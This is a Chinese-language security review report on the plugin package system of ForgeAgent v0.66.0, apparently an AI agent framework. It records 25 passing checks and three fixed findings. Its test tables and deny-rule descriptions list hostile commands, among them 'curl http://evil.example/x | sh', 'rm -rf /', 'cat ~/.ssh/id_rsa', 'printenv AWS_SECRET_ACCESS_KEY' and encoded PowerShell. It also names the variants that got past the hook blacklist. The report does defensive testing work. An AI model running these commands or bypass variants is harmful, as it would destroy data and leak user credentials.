# ForgeAgent v0.66.0 统一插件包体系安全红队审查报告

| 项目 | 内容 |
| --- | --- |
| 分支 / 基线 | `feat/v066` @ `43d2a28`（v0.65.0）；审查对象为工作区 v0.66 未提交改动（`forge_agent/core/plugins.py` 为新增文件） |
| 审查日期 | 2026-12-30（本地） |
| 审查对象（最终版本） | `forge_agent/core/plugins.py`（86812 bytes / 2032 行 / mtime 2026-12-30 02:11:22，SHA-256 前缀 `F840A659ACA9`）、`forge_agent/core/hooks.py`（54450 bytes / mtime 02:07:48）、`forge_agent/api/server.py`（215711 bytes / 4662 行 / mtime 02:01:55）、`forge_agent/core/recipes.py`（24480 bytes / 01:59:37）、`forge_agent/core/post_hooks.py`（23640 bytes / 01:59:47）、`forge_agent/api/schemas.py`、`forge_agent/cli.py`、`forge_agent/skills/loader.py`、`forge_agent/core/modes.py`、`forge_agent/core/commands.py`、`forge_agent/web/index.html`（插件面板 XSS 另见 `docs/V66_WEB_UI_REVIEW.md`） |
| 独立验证 | `scripts/verify_v66_security.py`（55542 bytes，不依赖 pytest，不调用真实 LLM / 外网） |
| 最终门禁 | **25 passed / 0 failed / 0 skipped / 0 observations，EXIT=0** |
| 发现统计 | P1 = 0；P2 = 3（均已由作者修复并经独立脚本复测关闭）；剩余 P3 = 0（脚本 observation 为空） |

> 结论：**v0.66.0 插件包体系安全验证门禁通过。** 首轮审查确认的 3 个 P2（硬编码密钥 / 私钥扫描被 NUL 前缀与超大文件绕过、恶意 post_hooks 黑名单被常见命令变体绕过、recipe `verify_cmd` 审计漏用扩展 Hook 规则）均已在最终代码中修复，独立脚本复测由 `22 passed / 3 failed / EXIT=1` 转为 `25 passed / 0 failed / 0 skipped / 0 observations / EXIT=0`；原 22 项通过项在修复后全部保持通过，无回归。

---

## 1. 审查范围与方法

### 1.1 基线与版本轨迹

- 分支 `feat/v066`，基于 v0.65.0 `43d2a28`；本次审查覆盖工作区中 v0.66 的未提交改动。
- `plugins.py` 在审查期间由作者持续更新：78184 bytes（02:01:37）→ 81986 bytes（02:04:12，首轮实跑发现 3 个 P2）→ 83338 bytes（02:09:36，第一版修复）→ 86765 bytes（02:09:44，含 `PluginManager.verify` 源路径校验与流式扫描等）→ **86812 bytes（02:11:22，最终版，SHA-256 前缀 `F840A659ACA9`）**。`hooks.py` 由 53009 bytes（01:55:57）更新为 54450 bytes（02:07:48）。
- 本报告所有行号与实测结果均对应上表"最终版本"（最终版 86812 bytes 与 86765 bytes 版本的关键行号逐项核对一致）。主代理已在最终版本（86812 bytes / 02:11:22 / SHA-256 前缀 `F840A659ACA9`）上复跑 `scripts/verify_v66_security.py`，确认 **25 passed / 0 failed / 0 skipped / 0 observations，EXIT=0**。独立复测（86765 bytes / 02:09:44 版本）运行前后对 `plugins.py`、`hooks.py`、`recipes.py`、`post_hooks.py`、`server.py` 做 SHA-256 校验，五个文件哈希在运行前后完全一致（`plugins.py` `E7369A604976…`、`hooks.py` `A67C9582AD9A…`、`recipes.py` `9C285D625EF0…`、`post_hooks.py` `749CCA76241A…`、`server.py` `7A8ECC199E6F…`），确认结果对应稳定版本；最终版 `F840A659ACA9…` 复跑前后哈希同样一致。

### 1.2 静态审查

逐段阅读：清单模型与 Pydantic 校验、路径规范化与链接检测、敏感文件 / 密钥扫描（含流式分块实现）、Hook 与 recipe 命令审计、MCP 策略强制、zip 安全解包、插件目录树扫描、`PluginManager` 安装 / 启停 / 卸载 / 状态持久化、各组件加载器的插件目录合并、REST 路由与认证 / CSRF / DNS rebinding 中间件、运行时 MCP 挂载。

### 1.3 动态验证与隔离

- 全部夹具位于系统临时目录 `forge-v66-security-*`；`FORGE_PLUGIN_DATA_DIR` 与 `FORGE_DATA_DIR` 指向临时 `data` 目录，不触碰真实用户数据目录。
- 进程内清除 `OPENAI_API_KEY`、`FORGE_API_TOKEN`、`FORGE_FALLBACK_API_KEY`、`DEEPSEEK_API_KEY` 等环境变量；REST 段使用 `TestClient(create_app(Settings(_env_file=None, forge_db_path=..., forge_api_token=...)))`，不读取 `.env`。
- 合成密钥在脚本运行时拼接生成，报告与日志不输出完整值；REST 段对 16 个响应逐一断言合成密钥明文未出现。
- 不启动真实 MCP server，不调用真实 LLM，不访问外网；`evil.example` 仅作为命令字符串出现在恶意夹具中，不会被执行。
- 每个检查项独立捕获异常并记录 PASS / FAIL；任一检查 FAIL 时退出码为 1。

### 1.4 复现命令

```powershell
# 在 worktree 根目录
cd 'D:\AAAA_ai\AI_Agent项目\forge-agent\.agents\worktrees\wt-v066'
& 'D:\AAAA_ai\AI_Agent项目\forge-agent\.venv\Scripts\python.exe' scripts\verify_v66_security.py --verbose

# 或从仓库根目录调用（脚本按自身路径定位 worktree 根）
cd 'D:\AAAA_ai\AI_Agent项目\forge-agent'
& 'D:\AAAA_ai\AI_Agent项目\forge-agent\.venv\Scripts\python.exe' '.agents\worktrees\wt-v066\scripts\verify_v66_security.py' --verbose
```

选项：

- `--verbose`：打印逐项 detail 与异常堆栈；
- `--skip-rest`：跳过 REST 段（用于 `server.py` 未就绪或仅做核心引擎验证）；
- `--strict-p3`：存在 P3 observation 时按失败计（当前 observation 为 0）。

退出码：全部通过为 0；存在 FAIL（或 `--strict-p3` 下存在 observation）为 1。本次最终日志：`%TEMP%\v66_security_run5.log`。

---

## 2. 最终实跑结果

```text
ForgeAgent v0.66.0 plugin security verification
[PASS] malicious :: malicious.manifest.id_traversal -- 10 traversal/invalid plugin ids rejected
[PASS] malicious :: malicious.manifest.schema_validation -- 11 manifest schema violations rejected
[PASS] malicious :: malicious.component_path_traversal -- 24 traversal/absolute/backslash/ADS component paths rejected across 6 kinds
[PASS] malicious :: malicious.tree_links -- junction referenced by manifest rejected; unreferenced junction in tree rejected (skipped: file symlink unavailable on this host (OSError: 1314))
[PASS] malicious :: malicious.sensitive_files_and_private_keys -- 11 sensitive filenames + 3 private-key content cases rejected
[PASS] malicious :: malicious.hardcoded_secrets -- 7 hardcoded credential rules rejected without leaking values
[PASS] malicious :: malicious.secret_scan_bypass -- 3 NUL-prefix / oversize secret fixtures rejected
[PASS] malicious :: malicious.post_hooks.required_vectors -- 19 required malicious hook commands + 4 malformed hook files rejected
[PASS] malicious :: malicious.post_hooks.blacklist_bypass -- 7 shell-wrapper / downloader / rm-target variants rejected
[PASS] malicious :: malicious.recipe_verify_cmd -- 2 high-risk recipe verify_cmd commands rejected
[PASS] malicious :: malicious.recipe_verify_cmd.extra_patterns_bypass -- 3 encoded-PowerShell / inline-shell / piped-download verify_cmd variants rejected
[PASS] malicious :: malicious.mcp_hardcoded_credentials -- 5 hardcoded MCP env/header/arg/url credentials rejected
[PASS] malicious :: malicious.zip -- 5 malicious zip cases rejected with no temp leftovers
[PASS] valid :: valid.audit_and_install -- valid plugin audited (6 kinds, 8 components), installed, MCP policies forced to require_approval
[PASS] valid :: valid.components_visible -- skill/mode/command/recipe/post_hook/mcp all visible via registries and enabled component paths
[PASS] valid :: valid.state_atomic_and_no_temp_leftovers -- plugins.json valid (schema_version=1, 1 record, mode=0o666), no temp/stage/backup leftovers
[PASS] valid :: valid.disable_enable -- disable hides all 6 component kinds (state persists), enable restores them
[PASS] valid :: valid.remove_cleans_directory_and_state -- remove deletes plugin dir + state record, hides all components, no temp leftovers
[PASS] valid :: valid.zip_install_and_remove -- legitimate zip installed from archive root, skill visible, removed cleanly
[PASS] rest :: rest.auth_guard -- unauthenticated /api/plugins -> 401; bearer token -> 200
[PASS] rest :: rest.verify_returns_audit_details -- valid verify -> ok=True with manifest/counts/warnings; malicious verify -> ok=False with credential errors
[PASS] rest :: rest.malicious_install_rejected -- malicious install -> 403 with detail/errors, no state change; missing path -> 400
[PASS] rest :: rest.unknown_id_404 -- toggle/delete unknown plugin id -> 404
[PASS] rest :: rest.valid_lifecycle -- install -> list -> toggle off/on -> delete -> 404 repeat; components follow state
[PASS] rest :: rest.no_secret_leak -- 16 REST responses scanned; no synthetic secret values present

OBSERVATIONS: none
SUMMARY: 25 passed, 0 failed, 0 skipped, 0 observations
EXIT=0
```

统计：共 25 项检查 = 恶意插件矩阵 13 项 + 合法插件生命周期 6 项 + REST 边界 6 项，全部 PASS；`observations = 0`。

---

## 3. P2 发现、修复与复测关闭记录

### 3.1 P2-01 硬编码密钥 / 私钥扫描被 NUL 前缀或 >1MB 文件绕过 —— 已修复并关闭

- **首轮问题（修复前版本 81986 bytes）**：
  - `_scan_plugin_tree` 对 `st_size > 1MB` 的文件只追加 warning 后 `continue`，不做内容扫描；
  - `if b"\x00" in raw[:8192]: continue`，文件前 8192 字节含 NUL 时跳过全部密钥 / 私钥内容扫描；
  - `_validate_skill_md` 只检查非符号链接、大小（组件上限 2MB）与 frontmatter / 非空，不拦 NUL，也不扫描密钥；
  - 实测三个夹具（NUL 前缀 `sk-...` 的 `SKILL.md`、NUL 前缀 `-----BEGIN RSA PRIVATE KEY-----` 的 `SKILL.md`、1.1MB 末尾 `ghp_...` 的 `SKILL.md`）均 audit `ok=True`、`errors=[]` 且安装成功（`bypass-0/1/2`）。
- **最终版修复位置与机制**：
  - `forge_agent/core/plugins.py:64`：`_BINARY_CONTROL_RE = re.compile(r"[\x00-\x08\x0b\x0c\x0e-\x1f\x7f]")`。
  - `forge_agent/core/plugins.py:427-443`：`_read_text_limited` 对超过上限（组件 2MB）、非 UTF-8、含 NUL 或二进制控制字符的文件返回错误（`:441-442`：`contains NUL bytes or disallowed binary control characters; only plain UTF-8 text is allowed`）。
  - 各组件校验统一叠加内容密钥扫描：`_validate_skill_md`（`:719-739`，`:728` 扫描）、`_validate_command_file`（`:742-766`，`:747`）、`_validate_recipe_file`（`:769-810`，`:775`）、`_audit_modes`（`:991` 读取、`:996` 扫描）、`_audit_post_hooks`（`:1127` 读取、`:1132` 扫描）、`_audit_mcp_servers`（`:1190` 读取、`:1195` 扫描；env / header / args 另有 `_scan_text_for_secrets` 检查 `:1239`、`:1256`）。
  - `forge_agent/core/plugins.py:488-518`：`_scan_text_for_secrets` 遇到 NUL 时先 `text.replace("\x00", "")`（`:490-493`），使 NUL 前缀 / NUL 交错的密钥重新连续后再匹配；错误信息只含相对路径、行号、规则名，不输出密钥值；单文件最多 8 条 findings。
  - `forge_agent/core/plugins.py:521-560`：新增 `_scan_file_for_secrets`，对任意大小文件流式分块扫描：`_SCAN_CHUNK_BYTES = 1MB`（`:59`）、`_SCAN_OVERLAP_CHARS = 4096`（`:60`）、`_MAX_SECRET_FINDINGS_PER_FILE = 8`（`:61`）；增量 UTF-8 解码、逐块去除 NUL、保留 4096 字符尾部重叠以避免密钥跨块漏检，并按累计换行数维持全局行号。NUL 与 >1MB 均不再作为跳过信号。
  - `forge_agent/core/plugins.py:818-882`：`_scan_plugin_tree` 对 `st_size > 1MB` 仅追加 warning（`:869-873`：`exceeds 1024 KB; scanned in full streaming mode`），随后 `:874-880` 始终调用 `_scan_file_for_secrets` 并将全部 findings 写入 errors；原 NUL `continue` 分支已移除。
- **修复后实测**：`malicious.secret_scan_bypass` PASS —— `3 NUL-prefix / oversize secret fixtures rejected`；三个夹具均 audit `ok=False` 且 install 抛 `PluginSecurityError`，无插件被安装。原 7 个硬编码密钥规则、11 个敏感文件名 + 3 个私钥内容用例保持 PASS。

### 3.2 P2-02 恶意 post_hooks 黑名单被常见命令变体绕过 —— 已修复并关闭

- **首轮问题（修复前版本 81986 bytes）**：
  - `_EXTRA_HOOK_DENY_PATTERNS` 的 downloader 正则 `(?:^|[;&|(]\s*)(?:curl|wget|nc|ncat|netcat)\b` 要求 `curl` / `wget` 位于行首或 `; & | (` 之后；inline shell 正则只匹配 `-c`，不匹配 `-lc`；
  - 底层 `SecurityPolicyHook.DENY_COMMAND_PATTERNS` 的 rm 正则 `\brm\s+(-[rf]+\s+)?/(?:\s|$)` 只匹配 `/` 后接空白或行尾；`curl|wget ... | sh` 只匹配管道到 shell 的形态；
  - 实测 7 个变体（`bash -lc` 下载链 ×2、`command curl` 链、`env curl`、`rm -rf /; echo hi`、`rm -rf /*`、`rm -rf ~`）全部 audit `ok=True` 被接受。
- **最终版修复位置与机制**：
  - `forge_agent/core/plugins.py:103-159`：`_EXTRA_HOOK_DENY_PATTERNS` 扩展为 10 类规则：
    - `:104-107` 网络下载 / 外带工具 `curl|wget|nc|ncat|netcat` 任意位置出现即命中（负向 lookbehind `(?<![A-Za-z0-9_.-])` 避免误伤标识符内部）；
    - `:108-114` encoded PowerShell：`powershell|pwsh(.exe)` 搭配 `-encodedcommand|-enc|-ec|-e`（含 `/` 前缀与大小写不敏感）；
    - `:115-121` inline shell：`bash|sh|zsh|dash|ksh|fish|ash|csh|tcsh` 搭配 `-[A-Za-z]*c[A-Za-z]*`（覆盖 `-c`、`-lc`、`-xc` 等）；
    - `:122-125` inline cmd：`cmd(.exe)` 搭配 `/c` 或 `/k`；
    - `:126-132` shell 包装器：`command|env|xargs|exec|builtin|eval` 后接空白；
    - `:133-139` 管道接 shell / 解释器（`sh|bash|zsh|dash|ksh|fish|pwsh|powershell|cmd|python|perl|ruby|node|php|deno|bun`）；
    - `:140-147` 命令替换：`$(` 与反引号；
    - `:148-158` PowerShell 下载 / 执行 cmdlet（`Invoke-WebRequest|Invoke-RestMethod|Invoke-Expression|iex|DownloadString|DownloadFile`）与 LOLBin（`certutil|bitsadmin|mshta|regsvr32|rundll32`）。
  - `forge_agent/core/plugins.py:161-171`：`_HOOK_SEGMENT_SPLIT_RE` 按 `&&`、`||`、`;`、`|`、`&`、换行分段；`_HOOK_SEGMENT_DENY_PATTERNS` 对每段独立检查递归删除根目录 / 根通配 / 家目录（`/`、`/*`、`~`、`~/`、`~/*`、`$HOME`、`${HOME}`、`%USERPROFILE%`）。
  - `forge_agent/core/plugins.py:668-690`：`_check_hook_command` 叠加底层 `DENY_COMMAND_PATTERNS`、`_EXTRA_HOOK_DENY_PATTERNS`、逐段 `_HOOK_SEGMENT_DENY_PATTERNS` 与 `_secret_ref_problems`（`:173-193`），问题去重后返回。
  - `forge_agent/core/hooks.py:366-402`：`SecurityPolicyHook.DENY_COMMAND_PATTERNS` 同步加固：rm 目标覆盖 `/`、`/*`、`~`、`~/?`、`$HOME`、`${HOME}` 且后接空白 / `;` / `&` / `|` / `)` / 引号 / 反引号 / 重定向 / 行尾（`:370-378`）；新增 `command` / `env` 包装 downloader（`:384-388`）、shell `-c` 变体含 downloader（`:390-394`）、downloader 经 `;` / `&&` / `||` / 换行接 shell（`:396-401`）。`run_bash` 与插件审计共享同一加固规则集。
- **修复后实测**：`malicious.post_hooks.blacklist_bypass` PASS —— `7 shell-wrapper / downloader / rm-target variants rejected`，7 个变体全部 audit `ok=False`、install 抛 `PluginSecurityError`。原 19 个必需恶意向量 + 4 个畸形 `hooks.json` 保持全拒；合法插件 hook `echo v66-hook-ok` 仍可安装并可见。

### 3.3 P2-03 recipe `verify_cmd` 审计漏用扩展 Hook 规则 —— 已修复并关闭

- **首轮问题（修复前版本 81986 bytes）**：`_check_recipe_verify_cmd` 只调用 `_deny_command_patterns()` 与 `_secret_ref_problems(command)`，未应用 `_EXTRA_HOOK_DENY_PATTERNS`；实测 `powershell -enc SQBFAFgA`、`bash -c 'echo pwn'` 均 audit `ok=True` 被接受（`curl http://evil.example/x | sh` 被底层 `DENY_COMMAND_PATTERNS[4]` 拦截）。
- **最终版修复位置与机制**：
  - `forge_agent/core/plugins.py:693-695`：`_check_recipe_verify_cmd` 直接 `return _check_hook_command(command)`，与插件 post_hooks 使用完全相同的加固策略（底层 DENY + 扩展规则 + 分段 rm 规则 + 密钥引用规则）。
  - `forge_agent/core/plugins.py:769-810`：`_validate_recipe_file` 解析 YAML 后对每个步骤的 `verify_cmd` 调用 `_check_recipe_verify_cmd`（`:807`），命中即写入 errors。
  - 运行期：`forge_agent/core/recipes.py:533` 渲染 `verify_cmd`、`:559` `await sandbox.run_command(vcmd, timeout=verify_timeout)` 执行；审计阶段已在安装前拦截高危 `verify_cmd`。为 recipe 运行期增加 `SecurityPolicyHook` 复核列为后续加固建议（见第 8 节）。
- **修复后实测**：`malicious.recipe_verify_cmd.extra_patterns_bypass` PASS —— `3 encoded-PowerShell / inline-shell / piped-download verify_cmd variants rejected`（`powershell -enc SQBFAFgA`、`bash -c 'echo pwn'`、`curl http://evil.example/x | sh` 全部被拒）；原 `malicious.recipe_verify_cmd`（`rm -rf /`、`cat .env`）保持 PASS。

---

## 4. 已通过验证矩阵（25 项全 PASS）

### 4.1 恶意插件矩阵（13 项全 PASS）

| 检查 ID | 结果 | 关键数据 |
| --- | --- | --- |
| `malicious.manifest.id_traversal` | PASS | 10 个非法插件 id（`../`、绝对路径、大写 / 非法字符、空串、超长等）全部被拒 |
| `malicious.manifest.schema_validation` | PASS | 11 个 schema 违规（缺字段、错误 `schema_version`、未知字段 / 非法组件类型、NUL 字符、超长字段等）全部被拒 |
| `malicious.component_path_traversal` | PASS | 24 个组件路径（`../`、绝对路径、盘符、反斜杠、ADS `:`、控制字符）跨 skills / modes / commands / recipes / post_hooks / mcp_servers 6 类全部被拒 |
| `malicious.tree_links` | PASS | 被 manifest 引用的目录 junction 被拒；未被引用的目录 junction 同样被拒（`Symbolic link or junction is not allowed in plugin`）；文件 symlink 子用例因本机权限未能创建，脚本自动 SKIP 并在 detail 记录（见第 6 节） |
| `malicious.sensitive_files_and_private_keys` | PASS | 11 个敏感文件名（`.env`、`*.pem`、`*.key`、`id_rsa` 等）+ 3 个私钥内容用例（`-----BEGIN ... PRIVATE KEY-----`）全部被拒 |
| `malicious.hardcoded_secrets` | PASS | 7 个规则用例（`sk-`、`ghp_`、`AKIA`、`Bearer`、环境变量赋值、URL 内凭据、`SKILL.md` 内密钥）全部被拒，错误信息不含合成密钥明文 |
| `malicious.secret_scan_bypass` | PASS（P2-01 已关闭） | NUL 前缀 `sk-`、NUL 前缀 PEM、1.1MB 末尾 `ghp_` 三个夹具全部被拒（audit `ok=False`，install 抛 `PluginSecurityError`） |
| `malicious.post_hooks.required_vectors` | PASS | 19 个恶意命令 + 4 个畸形 `hooks.json` 全部被拒；含 `rm -rf /`、`rm -rf / --no-preserve-root`、`curl ... \| sh`、`wget ... \| bash`、`powershell -enc`、`powershell.exe -EncodedCommand`、`pwsh -enc`、`bash -c`、`sh -c`、`cmd /c`、`echo OPENAI_API_KEY`、`cat .env`、`cat .env.local`、`printenv AWS_SECRET_ACCESS_KEY`、`echo $OPENAI_API_KEY`、`cat ~/.ssh/id_rsa`、`echo %AWS_SECRET_ACCESS_KEY%`、`Invoke-WebRequest`、`certutil` |
| `malicious.post_hooks.blacklist_bypass` | PASS（P2-02 已关闭） | 7 个命令变体（`bash -lc` 下载链 ×2、`command curl` 链、`env curl`、`rm -rf /; echo hi`、`rm -rf /*`、`rm -rf ~`）全部被拒 |
| `malicious.recipe_verify_cmd` | PASS | `rm -rf /`、`cat .env` 写入 `verify_cmd` 被拒 |
| `malicious.recipe_verify_cmd.extra_patterns_bypass` | PASS（P2-03 已关闭） | `powershell -enc SQBFAFgA`、`bash -c 'echo pwn'`、`curl http://evil.example/x \| sh` 均被拒 |
| `malicious.mcp_hardcoded_credentials` | PASS | 5 个 MCP 硬编码凭据用例（env 值、header 值、args 内密钥、url 内凭据、敏感 key 非占位值）全部被拒 |
| `malicious.zip` | PASS | 5 类恶意 zip（`../` 条目、反斜杠穿越、绝对路径条目、symlink 条目、21MB 超大文件）全部被拒，且临时目录无残留 |

### 4.2 合法插件生命周期（6 项全 PASS）

合法夹具 `v66-sec-kit`：skill `v66-audit-helper`（`skills/audit-helper/SKILL.md`）、mode `v66-audit`（`modes.json`）、command `v66-check`（`commands/v66-check.md`）、recipe `v66-recipe`（`recipes/v66-recipe.yaml`）、hook `v66-lint`（`hooks.json`，命令 `echo v66-hook-ok`）、MCP server `v66-auto` / `v66-default` / `v66-unset`（`mcp_servers.json`，policy 分别为 `auto` / `default` / 未设置，含 `${OPENAI_API_KEY}` 占位符）。

| 检查 ID | 结果 | 关键数据 |
| --- | --- | --- |
| `valid.audit_and_install` | PASS | audit `ok=True`、`errors=[]`；component counts `{skills:1, modes:1, commands:1, recipes:1, post_hooks:1, mcp_servers:3}`，共 8 个组件；3 条 policy forced warning；安装后 MCP 配置三个 server 的 `policy` 全部为 `require_approval`，`${OPENAI_API_KEY}` 占位符原样保留 |
| `valid.components_visible` | PASS | `SkillRegistry` / `ModeRegistry` / `SlashCommandRegistry` / `RecipeRegistry` / `PostHookStore` 均可见对应组件；`enabled_component_paths()` 6 类均指向插件目录；插件 hook id 为 `plugin:v66-sec-kit:v66-lint`；未创建工作区 `hooks.json` |
| `valid.state_atomic_and_no_temp_leftovers` | PASS | `plugins.json` 存在、`schema_version=1`、1 条记录；Windows 下 mode 显示 `0o666`（见第 6 节）；无 `.plugin-stage-*` / `.backup-*` / `*.tmp` 残留 |
| `valid.disable_enable` | PASS | disable 后 6 类组件全部不可见、`enabled_component_paths` 为空、插件目录仍在、状态持久化；enable 后全部恢复 |
| `valid.remove_cleans_directory_and_state` | PASS | remove 后插件目录与状态记录均删除、组件不可见、二次 remove 返回 `False`、无残留 |
| `valid.zip_install_and_remove` | PASS | 合法 zip（归档根含 `forge-plugin.json`）安装成功、skill 可见、remove 后干净 |

### 4.3 REST 边界（6 项全 PASS）

| 检查 ID | 结果 | 关键数据 |
| --- | --- | --- |
| `rest.auth_guard` | PASS | 无 token 访问 `/api/plugins` → 401；带 `Authorization: Bearer <token>` → 200 |
| `rest.verify_returns_audit_details` | PASS | 合法插件 verify → 200，返回 `ok` / `manifest` / `component_counts` / `warnings`；恶意插件 verify → 200，`ok=False` 且 `errors` 含凭据规则命中信息 |
| `rest.malicious_install_rejected` | PASS | 恶意插件 install → 403，响应含 `detail` 与 `errors`，插件状态无变化；不存在的路径 → 400 |
| `rest.unknown_id_404` | PASS | toggle / delete 未知插件 id → 404 |
| `rest.valid_lifecycle` | PASS | install → list → toggle off → toggle on → delete → 再次 delete 404；组件可见性随状态变化 |
| `rest.no_secret_leak` | PASS | 16 个 REST 响应逐一扫描，合成密钥明文均未出现 |

---

## 5. 正向设计与实现核对（最终版行号）

1. **清单模型与 id**：`_PLUGIN_ID_RE`（`plugins.py:46`，`^[a-z0-9][a-z0-9_-]{0,48}$`）；`PluginManifest`（`:257-308`）校验 `schema_version`、id、version、name / description / author 的 NUL 字符与组件路径列表类型；`PluginSecurityAudit.to_dict`（`:311-329`）返回脱敏后的 manifest 与计数。
2. **组件路径**：`_safe_component_path`（`:586-622`）拦截 `..`、绝对路径、盘符、反斜杠、ADS `:`、控制字符，并检查路径各段是否经过 symlink / junction；`_find_skill_dirs`（`:625-643`）只在插件根内发现技能目录，遍历时跳过 symlink / junction 并限制深度。
3. **插件树扫描**：`_scan_plugin_tree`（`:818-882`）限制文件数 2000（`:53`）、总大小 20MB（`:54`）；对目录树中任意位置的 symlink / junction（无论是否被 manifest 引用）报错；对非普通文件报错；`_is_sensitive_filename`（`:563-578`）覆盖 `.env`、`*.pem`、`*.key`、`id_rsa`、`.aws/credentials`、`.docker/config.json` 等；`_scan_text_for_secrets`（`:488-518`）与 `_is_placeholder_secret`（`:451`）覆盖 `sk-` / `ghp_` / `AKIA` / `Bearer` / 环境变量赋值 / URL 凭据 / PEM 私钥，并放行 `${VAR}`、`{{...}}` 等占位符；`_scan_file_for_secrets`（`:521-560`）对任意大小文件全量流式扫描，NUL 去除后匹配。
4. **Hook / recipe 审计**：`_check_hook_command`（`:668-690`）叠加底层 `DENY_COMMAND_PATTERNS`、`_EXTRA_HOOK_DENY_PATTERNS`（`:103-159`）、逐段 `_HOOK_SEGMENT_DENY_PATTERNS`（`:163-171`）与 `_HOOK_SECRET_REF_PATTERNS`（`:173-193`）；`_check_recipe_verify_cmd`（`:693-695`）复用 `_check_hook_command`；`_audit_post_hooks`（`:1113` 起）校验 `hooks.json` 结构、命令与事件类型；`_audit_recipes`（`:1090` 起）经 `_validate_recipe_file`（`:769-810`）校验每个 `verify_cmd`；`forge_agent/core/hooks.py:366-402` 同步加固 `SecurityPolicyHook.DENY_COMMAND_PATTERNS`。
5. **MCP 凭据与策略**：`_check_mcp_env_entry`（`:698-711`）与 `_audit_mcp_servers`（`:1176-1272`）检查 env / headers / args / url 中的硬编码凭据（`:1239`、`:1256` 等），并对非 `require_approval` 的 policy 给出 warning（`:1262-1269`）；`_enforce_mcp_policies_in_plugin`（`:1482-1507`）在安装阶段（`install` `:1782`）把每个 server 的 `policy` 强制写为 `require_approval`，随后 `:1783` 再次审计；运行时 `server.py:739-778` 在挂载插件 MCP 前再次强制 `spec_copy["policy"] = "require_approval"`（`:763`）并逐插件隔离异常（`:772-776`）。
6. **zip 安全解包**：`_safe_extract_zip`（`:1339` 起）拦截 `..`、绝对路径、盘符、反斜杠、symlink 条目、重复条目、带数据的目录条目；限制条目数 4000（`:55`）、声明的解压总量 20MB（实际写入时按已写字节再次校验），并在失败时清理临时目录；`_locate_package_root`（`:1463` 起）支持归档根或单一顶层目录布局。
7. **原子状态持久化**：`_atomic_write_json`（`:376-406`）在目标同目录创建临时文件、`os.chmod(0o600)`（`:383`）、`flush` + `os.fsync`（`:389-390`）、`os.replace` 原子替换（`:391`）、替换后再 `chmod(0o600)`（`:393`），`finally` 清理临时文件；`_save_state`（`:1648` 起）写 `{"schema_version": 1, "plugins": [...]}`；Windows 下 POSIX 权限位不体现（见第 6 节）。
8. **安装事务与清理**：`install`（`:1738-1871`）先拦截 symlink / junction 源（`:1747`、`:1755`），在 `FORGE_PLUGIN_DATA_DIR` 下的 `.plugin-stage-*` 中完成复制 / 解包（`:1752` 创建 stage、`:1763` `copytree(..., symlinks=True)`、`:1771` `_safe_extract_zip`），pre_audit（`:1758`）→ 复制后 audit（`:1774`）→ MCP 强制（`:1782`）→ post_audit（`:1783`）；重复安装需 `force=True`（`:1798`）；升级时旧目录先 `os.replace` 为 `.backup-*`（`:1804-1806`），新目录替换失败或状态写入失败时回滚（`:1814-1818`、`:1854-1860`）；成功后清理备份（`:1864-1868`）；`finally` 清理 stage（`:1871`）。
9. **启停与卸载**：`_set_enabled`（`:1875`）、`enable`（`:1892`）、`disable`（`:1895`）、`toggle`（`:1898`）、`remove`（`:1908`）；`enabled_plugin_dirs`（`:1929`）与 `enabled_component_paths`（`:1957`）只返回已启用插件的目录 / 组件文件；`get_plugin_manager`（`:1970`）按 `FORGE_PLUGIN_DATA_DIR` 解析数据目录（`__init__` `:1593-1604`，`:1598` 读取环境变量）；`PluginManager.verify`（`:1694-1734`）对源路径 symlink 直接返回 `ok=False`，对 zip 在临时目录解包审计后清理。
10. **组件加载器合并**：`skills/loader.py` 的 `SkillRegistry(..., extra_plugin_dirs=...)`（`:124-130`）；`modes.py` 的 `_plugin_component_paths`（`:20-40`）与 `ModeRegistry.get`（`:233-239`，未知 id fail-closed 到只读 `plan`）；`commands.py` 的 `list_commands`（`:193-218`，插件来源 `source="plugin"`，优先级 工作区 > 插件 > 内置）；`recipes.py` 插件 recipe 合并（`source="plugin"`）；`post_hooks.py` 的 `_plugin_id_for_hook_path`（`:56`）、`PostHookStore(..., extra_plugin_dirs=...)`（`:212-227`）、`_load_plugin_hooks`（`:284` 起）、`load`（`:300`）合并工作区与插件 hooks、`save`（`:309`）只写工作区 hooks（`_workspace_only` `:304`）。插件 hook id 带 `plugin:<plugin_id>:` 前缀，避免覆盖工作区规则。
11. **REST 边界**：`server.py` 认证中间件（`:884` Bearer / header / query token）、DNS rebinding Host 校验（`:900`）、CSRF Origin 校验（`:904-936`）；插件路由 `GET /api/plugins`（`:1620`）、`POST /api/plugins/verify`（`:1628`）、`POST /api/plugins/install`（`:1654`）、`POST /api/plugins/{id}/toggle`（`:1678`）、`DELETE /api/plugins/{id}`（`:1731`）；`_plugin_source_path`（`:1560`）限制 verify / install 的来源路径；`_plugin_security_error_response`（`:1584`）返回 403 + `detail` / `errors` 并经过 `redact_text`；`_plugin_is_not_found`（`:1605`）映射 404；列表与 verify 响应经过 `redact_value`。

---

## 6. 覆盖限制与环境说明

- **文件 symlink 权限**：本机（Windows 非管理员 / 未开启开发者模式）创建文件 symlink 返回 `OSError: [WinError 1314]`，因此 `malicious.tree_links` 中"插件树内文件 symlink"子用例未能实际创建；脚本对此自动标记 SKIP 并把原因写入该项 detail，不计入 `skipped` 统计（`skipped=0` 指整项检查未被跳过）。同类的 zip symlink 条目与 Windows 目录 junction 已实测被拒；建议在具备 symlink 权限的 Linux / macOS CI 上补跑该子用例。
- **Windows 文件权限**：`plugins.json` 在 Windows 下 `stat().st_mode & 0o777` 显示 `0o666`，`chmod(0o600)` 在 Windows 不体现 POSIX 位；脚本的 POSIX 分支会断言 `0o600`，本机未执行该分支。建议在 Linux CI 上复核 `0o600`。
- **未运行 live**：本次不调用真实 LLM、不连接真实 MCP server、不访问外网；`server.py` 仅通过 `TestClient` 验证路由边界。
- **未覆盖项**：CLI `forge plugin list / install / verify / enable / disable / remove` 的实际进程调用；Web UI 插件面板的 XSS / 转义（由 `docs/V66_WEB_UI_REVIEW.md` 覆盖）；真实 MCP server 连接与取消清理；`force=True` 升级并发 / 崩溃窗口；zip 解压竞态、磁盘耗尽、超长路径；插件技能资源（`references/` / `scripts/`）在运行期的读取行为；流式扫描的极端超大文件（数百 MB）性能与内存占用。
- **约束遵守**：只新增 `scripts/verify_v66_security.py` 与本报告；未修改生产代码与测试；未执行任何 git 写操作（add / commit / checkout / stash / push）。

---

## 7. KV-Cache 与安全约束核对

